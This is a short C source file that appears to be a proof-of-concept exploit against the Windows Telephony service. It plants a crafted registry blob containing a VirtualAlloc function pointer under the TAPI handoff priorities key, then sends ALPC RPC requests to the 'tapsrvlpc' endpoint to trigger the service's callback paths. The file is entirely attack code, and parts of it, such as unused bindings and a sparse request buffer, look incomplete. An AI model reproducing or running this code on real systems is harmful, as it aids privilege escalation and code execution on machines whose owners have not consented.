#include <windows.h>
#include <rpc.h>
#include <stdint.h>

extern long ClientAttach(void** ctx, long pid, long* evt, const wchar_t* a, wchar_t* b);
extern long ClientRequest(void* ctx, unsigned char* buf, long n, long* use);

void fake_handoff_entry(void) {
    HKEY hk = NULL;
    RegOpenKeyW(HKEY_CURRENT_USER, L"software\\microsoft\\windows\\currentversion\\telephony\\handoffpriorities", &hk);
    BYTE blob[94] = {0};
    HMODULE mod = GetModuleHandleW(L"KERNELBASE.dll");
    void* fn = GetProcAddress(mod, "VirtualAlloc");
    *(uint64_t*)(blob + 0x1e) = (uint64_t)fn;
    RegSetValueExW(hk, L"RequestMakeCall", 0, REG_BINARY, blob, sizeof(blob));
}

void trigger_tapi_rpc(void) {
    RPC_CSTR sb = NULL;
    RPC_BINDING_HANDLE h = NULL;
    RpcStringBindingComposeA(NULL, (RPC_CSTR)"ncalrpc", NULL, (RPC_CSTR)"tapsrvlpc", NULL, &sb);
    RpcBindingFromStringBindingA(sb, &h);
    void* ctx = NULL;
    long evt = 0;
    ClientAttach(&ctx, 1234, &evt, L"user", (wchar_t*)L"host");
    unsigned char buf[128] = {0};
    long used = 60;
    fake_handoff_entry();
    // FreeDialogInstance + TUISPIDLLCallback + TRequestMakeCall
    *(int*)buf = 0x10 / 8;
    ClientRequest(ctx, buf, 128, &used);
}
